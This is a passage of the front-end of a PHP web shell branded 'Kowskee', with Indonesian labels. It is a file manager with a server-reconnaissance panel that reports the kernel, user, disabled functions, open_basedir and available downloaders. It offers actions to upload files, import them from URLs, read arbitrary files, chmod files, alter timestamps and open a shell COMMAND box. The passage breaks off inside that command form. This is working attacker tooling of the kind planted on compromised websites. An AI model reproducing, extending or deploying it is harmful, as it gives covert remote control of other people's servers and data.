    .flash.err{background:rgba(239,68,68,0.35);color:#fff;border-color:rgba(239,68,68,0.6)}

    .modal{
        position:fixed;inset:0;
        background:rgba(0,0,0,0.55);
        backdrop-filter:blur(6px);-webkit-backdrop-filter:blur(6px);
        display:none;align-items:center;justify-content:center;
        z-index:50;animation:fadeIn .25s ease;
    }
    @keyframes fadeIn{from{opacity:0}to{opacity:1}}
    .modal.open{display:flex}
    .modal.minimized{display:none}
    .modal-box,.modal-box2{
        background:rgba(10,14,39,0.7);
        backdrop-filter:blur(28px) saturate(180%);
        -webkit-backdrop-filter:blur(28px) saturate(180%);
        border:1px solid var(--glass-border);
        border-radius:20px;
        padding:24px;
        box-shadow:0 25px 60px rgba(0,0,0,0.75), inset 0 1px 0 rgba(255,255,255,0.15);
        animation:modalIn .3s cubic-bezier(.34,1.56,.64,1);
    }
    @keyframes modalIn{from{opacity:0;transform:scale(.95) translateY(10px)}to{opacity:1;transform:scale(1) translateY(0)}}
    .modal-box{max-width:90vw;max-height:90vh;overflow:auto}
    .modal-box2{width:800px;max-width:90vw;max-height:90vh;overflow:auto}
    .modal-bar{display:flex;align-items:center;gap:8px;padding:8px 0 12px;border-bottom:1px solid var(--border);margin-bottom:14px}
    .modal-bar .grow{flex:1}
    .modal-bar button{background:transparent;border:none;color:#fff;cursor:pointer;font-size:16px;padding:4px 8px;border-radius:6px;transition:all .2s}
    .modal-bar button:hover{background:var(--hover)}

    .minichip{
        position:fixed;bottom:16px;right:16px;z-index:100;
        background:var(--accent-grad);
        color:#fff;border:none;border-radius:24px;
        padding:10px 18px;font-size:13px;font-weight:600;
        cursor:pointer;
        box-shadow:0 8px 25px rgba(124,92,255,0.7);
        transition:all .25s;
        text-shadow:none;
    }
    .minichip:hover{transform:translateY(-2px);box-shadow:0 12px 35px rgba(124,92,255,0.9)}

    .editor{
        width:100%;height:60vh;
        background:rgba(0,0,0,0.55);
        color:#fff;
        border:1px solid var(--glass-border);
        border-radius:12px;
        font-family:'JetBrains Mono','Fira Code',monospace;
        font-size:13px;padding:12px;
        transition:border-color .2s;
    }
    .editor:focus{outline:none;border-color:var(--accent);box-shadow:0 0 0 3px rgba(167,139,250,0.3)}
    .editor2{
        width:100%;height:380px;
        background:rgba(0,0,0,0.65);
        color:#7fff7f;
        border:1px solid var(--glass-border);
        border-radius:12px;
        font-family:'JetBrains Mono','Fira Code',monospace;
        font-size:13px;padding:14px;resize:none;
        text-align:left!important;direction:ltr!important;
    }
    select.editor, input.editor{height:auto;padding:10px 12px}
    input.editor::placeholder, textarea.editor::placeholder{color:#8b93b8}

    .pager{display:flex;gap:8px;align-items:center;padding:14px 20px;font-size:13px;flex-wrap:wrap}
    .pager a{padding:6px 12px;background:rgba(10,14,39,0.45);border:1px solid var(--glass-border);border-radius:8px;transition:all .2s;color:#fff;font-weight:500}
    .pager a:hover{background:rgba(124,92,255,0.4);border-color:var(--accent)}
    .pager .cur{background:var(--accent-grad);color:#fff;padding:6px 12px;border-radius:8px;font-weight:700;box-shadow:0 4px 15px rgba(124,92,255,0.6)}

    pre.diff{font-family:'JetBrains Mono',monospace;font-size:13px;line-height:1.6}
    .diff-add{background:rgba(34,197,94,0.3);color:#a7f3d0;display:block;padding:2px 6px;border-radius:4px}
    .diff-del{background:rgba(239,68,68,0.3);color:#fecaca;display:block;padding:2px 6px;border-radius:4px}

    .lightbox-img{max-width:90vw;max-height:85vh;border-radius:12px;box-shadow:0 25px 60px rgba(0,0,0,0.85)}

    .cmdbar{
        display:grid;
        grid-template-columns:repeat(auto-fit,minmax(180px,1fr));
        gap:12px;padding:16px 20px;
        border-top:1px solid var(--border);
        margin-top:12px;
    }
    .toolbar-footer{display:flex;justify-content:center;padding:14px 20px 24px;border-top:1px solid var(--border)}
    .toolbar-footer .btn{padding:12px 32px;font-size:15px;border-radius:12px}
    .cmdbox{
        display:flex;flex-direction:column;gap:8px;
        background:rgba(10,14,39,0.45);
        backdrop-filter:blur(12px);-webkit-backdrop-filter:blur(12px);
        border:1px solid var(--glass-border);
        border-radius:14px;padding:14px;
        transition:all .25s;
    }
    .cmdbox:hover{border-color:rgba(167,139,250,0.6);transform:translateY(-2px);box-shadow:0 8px 25px rgba(0,0,0,0.5)}
    .cmdbox label{font-size:11px;color:#e0e6ff;font-weight:700;text-transform:uppercase;letter-spacing:.8px;display:flex;align-items:center;gap:6px}
    .cmdbox input{
        width:100%;padding:8px 10px;
        border-radius:8px;
        border:1px solid var(--glass-border);
        background:rgba(0,0,0,0.5);
        color:#fff;font-size:13px;
        transition:all .2s;
    }
    .cmdbox input::placeholder{color:#8b93b8}
    .cmdbox input:focus{outline:none;border-color:var(--accent);box-shadow:0 0 0 3px rgba(167,139,250,0.3)}
    .cmdbox button{
        width:100%;padding:8px;
        border:none;border-radius:8px;
        background:var(--accent-grad);
        color:#fff;font-size:12px;font-weight:700;
        cursor:pointer;transition:all .2s;
        text-shadow:none;
    }
    .cmdbox button:hover{filter:brightness(1.15);transform:translateY(-1px)}
    .cmdbox button.danger{background:linear-gradient(135deg,#ef4444,#f97316)}

    .perm{font-family:'JetBrains Mono',monospace;font-weight:700}
    .perm.w{color:#6ee7a0}
    .perm.r{color:#fca5a5}

    .codebar{
        display:flex;align-items:center;gap:10px;
        padding:12px 16px;
        background:rgba(0,0,0,0.6);
        border-bottom:1px solid var(--glass-border);
        flex-wrap:wrap;
    }
    .codebar select{
        background:rgba(10,14,39,0.7);color:#fff;
        border:1px solid var(--glass-border);
        border-radius:8px;padding:6px 10px;font-size:13px;
        transition:all .2s;
    }
    .codebar select:hover,.codebar select:focus{border-color:var(--accent);outline:none}
    .codebar input[type="text"]{
        background:rgba(10,14,39,0.7);color:#fff;
        border:1px solid var(--glass-border);
        border-radius:8px;padding:6px 10px;font-size:13px;
    }

    .CodeMirror{
        height:calc(94vh - 60px);
        font-size:13px;
        font-family:'JetBrains Mono','Fira Code',monospace;
        border-radius:0 0 16px 16px;
    }

    .sysinfo{
        display:flex;align-items:center;gap:20px;
        font-family:'JetBrains Mono','Fira Code',monospace;
        font-size:12px;line-height:1.8;
        padding:16px 20px;margin:12px 20px;
        background:rgba(10,14,39,0.45);
        backdrop-filter:blur(14px) saturate(160%);
        -webkit-backdrop-filter:blur(14px) saturate(160%);
        border:1px solid var(--glass-border);
        border-radius:16px;
        color:#fff;
        box-shadow:var(--shadow);
    }
    .sysinfo-left{flex:1;min-width:0}
    .sysinfo-logo{height:230px;width:auto;border-radius:12px;flex-shrink:0;filter:drop-shadow(0 8px 20px rgba(124,92,255,0.6))}
    .sysinfo b{color:#67e8f9;font-weight:600}
    .sysinfo .on{color:#6ee7a0;font-weight:700;text-shadow:0 0 10px rgba(110,231,160,0.8)}
    .sysinfo .off{color:#fca5a5;font-weight:700}
    .hr{border:none;border-top:1px solid var(--border);margin:10px 0}

    .tabbar{
        display:flex;align-items:center;gap:8px;
        padding:10px 20px;
        border-bottom:1px solid var(--border);
        flex-wrap:wrap;
        background:rgba(10,14,39,0.35);
        backdrop-filter:blur(10px);-webkit-backdrop-filter:blur(10px);
    }
    .tab{
        display:inline-flex;align-items:center;gap:6px;
        padding:7px 12px;
        border:1px solid var(--glass-border);
        border-radius:10px;cursor:pointer;
        font-size:12px;color:#fff;
        background:rgba(10,14,39,0.45);
        backdrop-filter:blur(8px);-webkit-backdrop-filter:blur(8px);
        transition:all .25s;
        font-weight:500;
    }
    .tab:hover{background:rgba(124,92,255,0.4);color:#fff;border-color:var(--accent);transform:translateY(-1px)}
    .tab.active{background:var(--accent-grad);color:#fff;border-color:transparent;box-shadow:0 4px 15px rgba(124,92,255,0.6)}
    .tab.active:hover{color:#fff}
    .tab a{color:inherit;text-decoration:none}
    .tab .tablink{font-weight:600}
    .tab .tx{font-size:12px;color:inherit;padding:0 5px;border-radius:4px;opacity:.8;line-height:1.4;transition:all .2s}
    .tab .tx:hover{opacity:1;background:rgba(0,0,0,0.4)}
    .tabadd{border-style:dashed;background:transparent}
    .tabadd:hover{background:rgba(124,92,255,0.3)}

    .ctxmenu{
        position:fixed;z-index:120;
        background:rgba(10,14,39,0.92);
        backdrop-filter:blur(24px) saturate(180%);
        -webkit-backdrop-filter:blur(24px) saturate(180%);
        border:1px solid var(--glass-border);
        border-radius:14px;
        box-shadow:0 20px 50px rgba(0,0,0,0.75), inset 0 1px 0 rgba(255,255,255,0.15);
        min-width:190px;padding:6px;font-size:13px;
        animation:menuIn .15s ease;
    }
    @keyframes menuIn{from{opacity:0;transform:scale(.95)}to{opacity:1;transform:scale(1)}}
    .ctxmenu a{display:block;padding:8px 14px;color:#fff;text-decoration:none;border-radius:8px;transition:all .15s;font-weight:500}
    .ctxmenu a:hover{background:var(--accent-grad);color:#fff;transform:translateX(2px)}
    .ctxmenu .sep{height:1px;background:var(--border);margin:4px 0}

    .loading{
        position:fixed;inset:0;
        background:rgba(10,14,39,0.7);
        backdrop-filter:blur(8px);-webkit-backdrop-filter:blur(8px);
        display:none;align-items:center;justify-content:center;
        z-index:200;
    }
    .loading-box{
        background:rgba(10,14,39,0.92);
        backdrop-filter:blur(30px) saturate(180%);
        -webkit-backdrop-filter:blur(30px) saturate(180%);
        border:1px solid var(--glass-border);
        border-radius:20px;
        padding:30px 36px;text-align:center;min-width:280px;
        box-shadow:0 25px 60px rgba(0,0,0,0.8), inset 0 1px 0 rgba(255,255,255,0.15);
    }
    .spinner{
        width:44px;height:44px;
        border:3px solid rgba(255,255,255,0.15);
        border-top-color:var(--accent);
        border-right-color:var(--accent2);
        border-radius:50%;margin:0 auto 16px;
        animation:spin .8s linear infinite;
    }
    @keyframes spin{to{transform:rotate(360deg)}}
    .lt{font-size:14px;color:#fff;margin-bottom:16px;word-break:break-all}
    .lt.err{color:#fca5a5;font-weight:600}

    .footer{
        padding:20px;
        border-top:1px solid var(--border);
        text-align:center;color:#e0e6ff;font-size:12px;
        margin-top:20px;
        background:rgba(10,14,39,0.4);
        backdrop-filter:blur(10px);-webkit-backdrop-filter:blur(10px);
    }
    .footer b{background:linear-gradient(135deg,#c4b5fd,#67e8f9);-webkit-background-clip:text;background-clip:text;-webkit-text-fill-color:transparent;font-weight:800;filter:drop-shadow(0 2px 4px rgba(0,0,0,0.6))}

    ::-webkit-scrollbar{width:10px;height:10px}
    ::-webkit-scrollbar-track{background:rgba(0,0,0,0.4)}
    ::-webkit-scrollbar-thumb{
        background:linear-gradient(135deg,rgba(167,139,250,0.7),rgba(34,211,238,0.7));
        border-radius:5px;
        border:2px solid transparent;
        background-clip:padding-box;
    }
    ::-webkit-scrollbar-thumb:hover{
        background:linear-gradient(135deg,rgba(167,139,250,1),rgba(34,211,238,1));
        background-clip:padding-box;
    }

    .table-wrap{overflow-x:auto;-webkit-overflow-scrolling:touch}
    @media (max-width:768px){
        .top{flex-wrap:wrap;gap:8px;padding:12px 14px}
        .sysinfo{flex-direction:column;align-items:stretch;gap:12px;margin:10px 12px}
        .sysinfo-left{width:100%}
        .sysinfo-logo{height:100px;align-self:center}
        .toolbar{flex-wrap:wrap;padding:10px 12px}
        .table-wrap table{min-width:620px}
        .table-wrap{margin:8px 12px}
        .cmdbar{grid-template-columns:1fr 1fr;padding:12px 10px;gap:10px}
        .modal-box,.modal-box2{max-width:96vw;max-height:92vh;padding:18px;border-radius:16px}
        .btn{padding:9px 13px;font-size:13px}
        .pager{flex-wrap:wrap;gap:6px;padding:12px 14px}
        th,td{padding:8px 10px;font-size:12px}
        .codebar{flex-wrap:wrap}
        .tabbar{padding:8px 12px}
    }
    @media (max-width:480px){
        .cmdbar{grid-template-columns:1fr}
        .top h1{font-size:16px}
        .toolbar form{margin-left:0}
    }
    </style>
    </head><body>

    <div class="top">
    <h1>Kowskee</h1>
    <div class="breadcrumb"><?php
        $root = realpath($ROOT_DIR);
        $parts = ($cwd === $root) ? [] : array_values(array_filter(explode('/', substr($cwd, strlen($root)))));
        $acc = $root;
        echo '<a href="' . $_SERVER['PHP_SELF'] . '?dir=' . urlencode($root) . '">🏠</a>';
        foreach ($parts as $part) {
            $acc .= '/' . $part;
            echo '<span> / </span><a href="' . $_SERVER['PHP_SELF'] . '?dir=' . urlencode($acc) . '">' . e($part) . '</a>';
        }
    ?></div>
    <div style="flex:1"></div>
    <a class="btn" href="#" onclick="openModal('aboutmodal');return false">ℹ️ About</a>
    <a class="btn danger" href="#" onclick="document.getElementById('logout').submit()">Keluar</a>
    <form id="logout" method="post" style="display:none"><input type="hidden" name="action" value="logout"></form>
    </div>
    <?php endif; ?>

    <?php
    if ($editPath !== null && is_file($editPath)) {
        $content = fm_read($editPath);
    ?>
    <div style="max-width:900px;margin:16px auto;padding:0 16px">
        <h3>✏️ Edit: <?php echo e(basename($editPath)); ?></h3>
        <form method="post">
            <input type="hidden" name="action" value="save_edit">
            <input type="hidden" name="path" value="<?php echo e($editPath); ?>">
            <textarea class="editor" name="content"><?php echo e($content === false ? '' : $content); ?></textarea>
            <br><br><button class="btn primary" type="submit">💾 Simpan</button>
            <a class="btn" href="<?php echo $_SERVER['PHP_SELF']; ?>?dir=<?php echo urlencode($cwd); ?>">Batal</a>
        </form>
    </div>
    <?php
        exit;
    }

    if (isset($_GET['view'])) {
        $vpath = real_inside($_GET['view']);
        if ($vpath && is_file($vpath)) {
            if (is_image(['name' => basename($vpath)])) {
                header('Content-Type: ' . mime_content_type($vpath));
                readfile($vpath);
                exit;
            }
            $vcontent = fm_read($vpath);
            $isBinary = ($vcontent !== false && strpos($vcontent, " ") !== false);
            ?>
    <!DOCTYPE html>
    <html lang="id"><head><meta charset="utf-8"><title>View</title>
    <style>
    body{margin:0;background:#0a0e27;color:#e8ecff;font-family:'JetBrains Mono',monospace;font-size:14px}
    .bar{display:flex;align-items:center;gap:12px;padding:12px 20px;background:rgba(255,255,255,0.08);backdrop-filter:blur(20px);border-bottom:1px solid rgba(255,255,255,0.15)}
    .bar a{color:#67e8f9;text-decoration:none}
    pre{font-family:'JetBrains Mono',monospace;font-size:13px;line-height:1.5;margin:0;padding:16px 20px;overflow:auto;white-space:pre-wrap;word-break:break-all}
    .ln{color:#5a6285;user-select:none;display:inline-block;width:3.5em;text-align:right;margin-right:1em}
    </style></head><body>
    <div class="bar"><a href="?dir=<?php echo urlencode(dirname($vpath)); ?>">← Kembali</a> <strong><?php echo e(basename($vpath)); ?></strong></div>
    <?php if ($isBinary): ?><pre>[File binary — tidak bisa di-preview]</pre>
    <?php else:
        $lines = explode("n", $vcontent === false ? '' : $vcontent);
        echo '<pre>';
        foreach ($lines as $i => $line) echo '<span class="ln">' . ($i + 1) . '</span>' . e($line) . "n";
        echo '</pre>';
    endif; ?>
    </body></html>
    <?php
            exit;
        }
    }

    if ($infoPath !== null && file_exists($infoPath)) {
        $st = stat($infoPath);
    ?>
    <div style="max-width:560px;margin:16px auto;padding:0 16px">
        <div class="modal-box">
        <h3>ℹ️ Info</h3>
        <table>
            <tr><th>Nama</th><td><?php echo e(basename($infoPath)); ?></td></tr>
            <tr><th>Path</th><td><?php echo e($infoPath); ?></td></tr>
            <tr><th>Tipe</th><td><?php echo is_dir($infoPath) ? 'Folder' : 'File'; ?></td></tr>
            <tr><th>Ukuran</th><td><?php echo is_dir($infoPath) ? '-' : number_format(filesize($infoPath)); ?> bytes</td></tr>
            <tr><th>Permission</th><td><?php echo e(substr(sprintf('%o', fileperms($infoPath)), -4)); ?></td></tr>
            <tr><th>Modified</th><td><?php echo date('Y-m-d H:i:s', filemtime($infoPath)); ?></td></tr>
            <tr><th>Owner</th><td><?php echo e(@posix_getpwuid($st['uid'])['name'] ?? $st['uid']); ?></td></tr>
        </table>
        <p><a href="<?php echo $_SERVER['PHP_SELF']; ?>?dir=<?php echo urlencode($cwd); ?>">← Kembali</a></p>
        </div>
    </div>
    <?php
        exit;
    }

    if ($diffA !== null && is_file($diffA) && isset($_GET['diffb'])) {
        $diffB = real_inside($_GET['diffb']);
        if ($diffB && is_file($diffB)) {
            $la = file($diffA); $lb = file($diffB);
            $out = '';
            $max = max(count($la), count($lb));
            for ($i = 0; $i < $max; $i++) {
                $a = $la[$i] ?? '';
                $b = $lb[$i] ?? '';
                if ($a === $b) $out .= '<div>  ' . e(rtrim($a)) . '</div>';
                else {
                    if ($a !== '') $out .= '<div class="diff-del">- ' . e(rtrim($a)) . '</div>';
                    if ($b !== '') $out .= '<div class="diff-add">+ ' . e(rtrim($b)) . '</div>';
                }
            }
            ?>
    <div style="max-width:900px;margin:16px auto;padding:0 16px"><div class="modal-box">
        <h3>🔍 Diff: <?php echo e(basename($diffA)); ?> vs <?php echo e(basename($diffB)); ?></h3>
        <pre class="diff"><?php echo $out; ?></pre>
        <p><a href="<?php echo $_SERVER['PHP_SELF']; ?>?dir=<?php echo urlencode($cwd); ?>">← Kembali</a></p>
    </div></div><?php
            exit;
        }
    }
    ?>
    <?php if (!$ajax): ?>
    <div class="sysinfo">
        <div class="sysinfo-left">
        <div>Uname: <b><?php echo e($uname); ?></b></div>
        <div>User: <?php echo e($uid); ?> [ <b><?php echo e($uname_user); ?></b> ] Group: <?php echo e($gid); ?> [ <b><?php echo e($gname); ?></b> ]</div>
        <div>PHP: <b><?php echo e($phpv); ?></b> Safe Mode: <span class="<?php echo $safemode === 'ON' ? 'on' : 'off'; ?>"><?php echo e($safemode); ?></span></div>
        <div>ServerIP: <b><?php echo e($serverip); ?></b> Your IP: <b><?php echo e($yourip); ?></b></div>
        <div>DateTime: <b><?php echo date('Y-m-d H:i:s'); ?></b></div>
        <div>HDD: Total:<b><?php echo format_bytes($disk_total); ?></b> Free:<b><?php echo format_bytes($disk_free); ?></b> [<?php echo $disk_pct; ?>%]</div>
        <div>Useful: <?php echo $useful ? e(implode(' ', $useful)) : '<span class="off">none</span>'; ?></div>
        <div>Downloader: <?php echo $dl ? e(implode(' ', $dl)) : '<span class="off">none</span>'; ?></div>
        <div>Disable Functions: <b><?php echo e($disable); ?></b></div>
        <div>
            CURL: <span class="<?php echo $curl === 'ON' ? 'on' : 'off'; ?>"><?php echo $curl; ?></span> |
            SSH2: <span class="<?php echo $ssh2 === 'ON' ? 'on' : 'off'; ?>"><?php echo $ssh2; ?></span> |
            MySQL: <span class="<?php echo $mysql === 'ON' ? 'on' : 'off'; ?>"><?php echo $mysql; ?></span> |
            MSSQL: <span class="<?php echo $mssql === 'ON' ? 'on' : 'off'; ?>"><?php echo $mssql; ?></span> |
            PgSQL: <span class="<?php echo $pg_ext === 'ON' ? 'on' : 'off'; ?>"><?php echo $pg_ext; ?></span> |
            Oracle: <span class="<?php echo $oracle === 'ON' ? 'on' : 'off'; ?>"><?php echo $oracle; ?></span> |
            CGI: <span class="<?php echo $cgi === 'ON' ? 'on' : 'off'; ?>"><?php echo $cgi; ?></span>
        </div>
        <div>Open_basedir: <b><?php echo e($obd); ?></b></div>
        <div>Software: <b><?php echo e($software); ?></b></div>
        </div>
        <img class="sysinfo-logo" src="https://i.ibb.co.com/JwS6cqFM/Kowskeev2.png" alt="logo">
    </div>

    <div class="toolbar">
        <form method="post" enctype="multipart/form-data" style="display:flex;gap:8px;align-items:center">
            <input type="hidden" name="action" value="upload">
            <input type="hidden" name="dir" class="curdir" value="<?php echo e($cwd); ?>">
            <input type="file" name="files[]" multiple id="fileinput" style="display:none" onchange="this.form.submit()">
            <button type="button" class="btn primary" onclick="document.getElementById('fileinput').click()">⬆ Upload File</button>
        </form>
        <button class="btn" onclick="openNewFile()">📄 File baru</button>
        <button class="btn" onclick="openModal('mkdir')">📁 Folder baru</button>
        <button class="btn" onclick="openModal('import')">🌐 Download URL</button>
        <button class="btn" onclick="openModal('command')">🌐 COMMAND</button>
        <?php if (!empty($_SESSION['clipboard'])): ?>
            <form method="post" style="display:inline"><input type="hidden" name="action" value="paste"><input type="hidden" name="dir" class="curdir" value="<?php echo e($cwd); ?>"><button class="btn primary">📋 Paste (<?php echo e($_SESSION['clipboard']['mode']); ?>)</button></form>
        <?php endif; ?>
        <form style="display:flex;gap:6px;margin-left:auto">
            <input type="hidden" name="dir" value="<?php echo e($cwd); ?>">
            <input type="text" name="q" value="<?php echo e($search); ?>" placeholder="Cari..." class="editor" style="height:auto;width:180px">
            <button class="btn">🔍</button>
        </form>
    </div>
    <?php endif; ?>

    <?php if (!$ajax): ?><div id="content"><?php endif; ?>
    <?php if ($flash) echo '<div class="flash ' . ($flash['ok'] ? 'ok' : 'err') . '">' . e($flash['m']) . '</div>'; ?>
    <div class="toolbar" style="border-top:1px solid var(--border)">
        <span style="color:#e0e6ff">📍 PWD:</span>
        <div class="breadcrumb"><?php
            $absParts = array_values(array_filter(explode('/', $cwd)));
            $acc2 = '';
            if (empty($absParts)) {
                echo '<a href="?dir=' . urlencode('/') . '">/</a>';
            } else {
                foreach ($absParts as $i => $part) {
                    $acc2 .= '/' . $part;
                    echo '<a href="?dir=' . urlencode($acc2) . '">' . ($i === 0 ? '/' : '') . e($part) . '</a>';
                    if ($i < count($absParts) - 1) echo '<span>/</span>';
                }
            }
        ?></div>
        <a class="btn" href="?dir=<?php echo urlencode($ROOT_DIR); ?>" style="margin-right:auto">🏠 Home</a>
    </div>

    <div class="tabbar" id="tabbar">
        <?php foreach ($_SESSION['dirtabs'] as $i => $t): ?>
            <span class="tab<?php echo $i === $_SESSION['activetab'] ? ' active' : ''; ?>" title="<?php echo e($t); ?>">
                <a class="tablink" href="?tab=<?php echo $i; ?>">📁 <?php echo $t === '/' ? '/' : e(basename($t)); ?></a>
                <a class="tx" href="?action=close_tab&tab=<?php echo $i; ?>" title="Tutup tab">✕</a>
            </span>
        <?php endforeach; ?>
        <span class="tab tabadd"><a href="?action=add_tab" title="Tab baru">＋</a></span>
    </div>

    <form method="post" id="batchform">
    <input type="hidden" name="action" value="batch_delete">
    <input type="hidden" name="dir" value="<?php echo e($cwd); ?>">
    <div class="table-wrap">
    <table>
    <thead><tr>
    <th><input type="checkbox" id="checkall"></th>
    <th><a href="?dir=<?php echo urlencode($cwd); ?>&sort=name&q=<?php echo e($search); ?>">Nama</a></th>
    <th><a href="?dir=<?php echo urlencode($cwd); ?>&sort=size&q=<?php echo e($search); ?>">Ukuran</a></th>
    <th><a href="?dir=<?php echo urlencode($cwd); ?>&sort=mtime&q=<?php echo e($search); ?>">Modified</a></th>
    <th>Owner</th>
    <th>Perm</th>
    <th>Aksi</th>
    </tr></thead>
    <tbody>
    <?php $up = dirname($cwd); ?>
    <tr>
    <td></td>
    <td class="name" colspan="2"><a href="?dir=<?php echo urlencode($up); ?>">📁 <strong>..</strong></a></td>
    <td></td><td></td><td></td><td></td>
    </tr>
    <?php foreach ($slice as $f): ?>
    <tr data-path="<?php echo e($f['path']); ?>" data-isdir="<?php echo $f['dir'] ? '1' : '0'; ?>" data-name="<?php echo e($f['name']); ?>" data-perm="<?php echo e($f['perm']); ?>">
    <td><input type="checkbox" name="items[]" value="<?php echo e($f['path']); ?>"></td>
    <td class="name">
        <?php echo icon_for($f); ?>
        <?php if ($f['dir']): ?><a href="?dir=<?php echo urlencode($f['path']); ?>"><?php echo e($f['name']); ?></a>
        <?php else: ?>
            <?php if (is_image($f)): ?><a href="?dir=<?php echo urlencode($cwd); ?>&view=<?php echo urlencode($f['path']); ?>" class="viewlink" data-full="<?php echo e($f['path']); ?>"><?php echo e($f['name']); ?></a>
            <?php else: ?><a href="#" onclick="openCode('<?php echo e($f['path']); ?>','<?php echo e($f['name']); ?>',true);return false"><?php echo e($f['name']); ?></a><?php endif; ?>
        <?php endif; ?>
    </td>
    <td><?php echo $f['dir'] ? '-' : number_format($f['size']); ?></td>
    <td><a href="#" title="Ubah timestamp" onclick="touchItem('<?php echo e($f['path']); ?>','<?php echo date('Y-m-d H:i:s', $f['mtime']); ?>');return false"><?php echo date('Y-m-d H:i', $f['mtime']); ?></a></td>
    <td><?php echo e($f['owner']); ?></td>
    <td><a href="#" class="perm <?php echo is_writable($f['path']) ? 'w' : 'r'; ?>" onclick="chmodItem('<?php echo e($f['path']); ?>','<?php echo e($f['perm']); ?>');return false"><?php echo e($f['perm']); ?></a></td>
    <td style="white-space:nowrap">
        <?php if (!$f['dir']): ?><a href="#" onclick="openCode('<?php echo e($f['path']); ?>','<?php echo e($f['name']); ?>',true);return false">✏️</a> <?php endif; ?>
        <a href="#" onclick="chmodItem('<?php echo e($f['path']); ?>','<?php echo e($f['perm']); ?>');return false">🔑</a>
        <a href="?dir=<?php echo urlencode($cwd); ?>&info=<?php echo urlencode($f['path']); ?>">ℹ️</a>
        <a href="?dir=<?php echo urlencode($cwd); ?>&download=<?php echo urlencode($f['path']); ?>&action=download">⬇️</a>
        <a href="#" onclick="renameItem('<?php echo e($f['path']); ?>','<?php echo e($f['name']); ?>');return false">📝</a>
        <a href="#" onclick="copyItem('<?php echo e($f['path']); ?>','copy');return false">📄</a>
        <a href="#" onclick="copyItem('<?php echo e($f['path']); ?>','move');return false">✂️</a>
        <?php if (preg_match('/.(zip|tar|tar.gz|tar.bz2|gz|bz2)$/', $f['name'])): ?><a href="#" onclick="extractItem('<?php echo e($f['path']); ?>');return false">📤</a> <?php endif; ?>
        <a href="#" class="danger" onclick="delItem('<?php echo e($f['path']); ?>','<?php echo e($f['name']); ?>');return false">🗑️</a>
    </td>
    </tr>
    <?php endforeach; ?>
    </tbody>
    </table>
    </div>
    </form>

    <div class="pager">
        <?php if ($page > 1): ?><a href="?dir=<?php echo urlencode($cwd); ?>&page=<?php echo $page - 1; ?>&sort=<?php echo e($sort); ?>&q=<?php echo e($search); ?>">‹ Prev</a><?php endif; ?>
        <span class="cur"><?php echo $page; ?> / <?php echo $pages; ?></span>
        <?php if ($page < $pages): ?><a href="?dir=<?php echo urlencode($cwd); ?>&page=<?php echo $page + 1; ?>&sort=<?php echo e($sort); ?>&q=<?php echo e($search); ?>">Next ›</a><?php endif; ?>
        <span style="color:#e0e6ff">(<?php echo $total; ?> item)</span>
        <span style="margin-left:auto">
            <button class="btn danger" onclick="batchDelete()">🗑️ Hapus terpilih</button>
        </span>
    </div>
    <?php if (!$ajax): ?></div><?php endif; ?>
    <?php if (!$ajax): ?>
    <div class="cmdbar">
        <form method="post" class="cmdbox">
            <label>📄 Make File</label>
            <input type="hidden" name="action" value="create_file"><input type="hidden" name="dir" class="curdir" value="<?php echo e($cwd); ?>">
            <input type="text" name="name" placeholder="nama.txt">
            <button type="submit">Submit</button>
        </form>
        <form method="post" class="cmdbox">
            <label>📁 Make Dir</label>
            <input type="hidden" name="action" value="create_dir"><input type="hidden" name="dir" class="curdir" value="<?php echo e($cwd); ?>">
            <input type="text" name="name" placeholder="folder">
            <button type="submit">Submit</button>
        </form>
        <form method="post" class="cmdbox">
            <label>🗑️ Delete</label>
            <input type="hidden" name="action" value="delete">
            <input type="text" name="path" placeholder="/path/file">
            <button type="submit" class="danger">Submit</button>
        </form>
        <form method="post" class="cmdbox">
            <label>🔑 Chmod</label>
            <input type="hidden" name="action" value="chmod">
            <input type="text" name="path" placeholder="/path/file">
            <input type="text" name="mode" placeholder="0644">
            <button type="submit">Submit</button>
        </form>
        <form method="get" class="cmdbox">
            <label>📂 Change Dir</label>
            <input type="text" name="dir" value="<?php echo e($cwd); ?>" placeholder="/path">
            <button type="submit">Submit</button>
        </form>
        <form class="cmdbox" onsubmit="return readFileCmd(this)">
            <label>👁️ Read File</label>
            <input type="text" name="view" placeholder="/path/file">
            <button type="submit">Submit</button>
        </form>
    </div>

    <div class="toolbar-footer">
        <button class="btn primary" onclick="openModal('command')">🌐 COMMAND</button>
    </div>

    <div class="modal" id="mkfile" data-title="File baru"><div class="modal-box">
        <div class="modal-bar"><span class="grow"><strong>📄 File baru</strong></span><button onclick="minimizeModal('mkfile')">—</button><button onclick="closeModal('mkfile')">✖</button></div>
        <form method="post"><input type="hidden" name="action" value="create_file"><input type="hidden" name="dir" class="curdir" value="<?php echo e($cwd); ?>">
        <input class="editor" style="height:auto" name="name" placeholder="nama.txt">
        <p style="margin:8px 0 4px">Isi (opsional)</p>
        <textarea class="editor" style="height:140px" name="content" placeholder="isi file..."></textarea><br><br>
        <button class="btn primary">Buat</button> <button type="button" class="btn" onclick="closeModal('mkfile')">Batal</button>
        </form></div></div>

    <div class="modal" id="mkdir" data-title="Folder baru"><div class="modal-box">
        <div class="modal-bar"><span class="grow"><strong>📁 Folder baru</strong></span><button onclick="minimizeModal('mkdir')">—</button><button onclick="closeModal('mkdir')">✖</button></div>
        <form method="post"><input type="hidden" name="action" value="create_dir"><input type="hidden" name="dir" class="curdir" value="<?php echo e($cwd); ?>">
        <input class="editor" style="height:auto" name="name" placeholder="folder"><br><br>
        <button class="btn primary">Buat</button> <button type="button" class="btn" onclick="closeModal('mkdir')">Batal</button>
        </form></div></div>

    <div class="modal" id="import" data-title="Import URL"><div class="modal-box">
        <div class="modal-bar"><span class="grow"><strong>🌐 Import URL</strong></span><button onclick="minimizeModal('import')">—</button><button onclick="closeModal('import')">✖</button></div>
        <form method="post"><input type="hidden" name="action" value="import"><input type="hidden" name="dir" class="curdir" value="<?php echo e($cwd); ?>">
        <input class="editor" style="height:auto" name="url" placeholder="https://..."><br><br>
        <button class="btn primary">Import</button> <button type="button" class="btn" onclick="closeModal('import')">Batal</button>
        </form></div></div>

    <div class="modal" id="command" data-title="COMMAND"><div class="modal-box2">
        <div class="modal-bar" style="margin-bottom:12px">
        <span class="grow"><strong>🌐 COMMAND</strong></span>
        <button type="button" onclick="minimizeModal('command')">—</button>
        <button type="button" onclick="closeModal('command')">✖</button>
        </div>
        <form method="post" onsubmit="return commandSubmit(this)" style="display:flex;flex-direction:column;gap:8px">
        <input type="hidden" name="action" value="command"><input type="hidden" name="dir" class="curdir" value="<?php echo e($cwd); ?>">
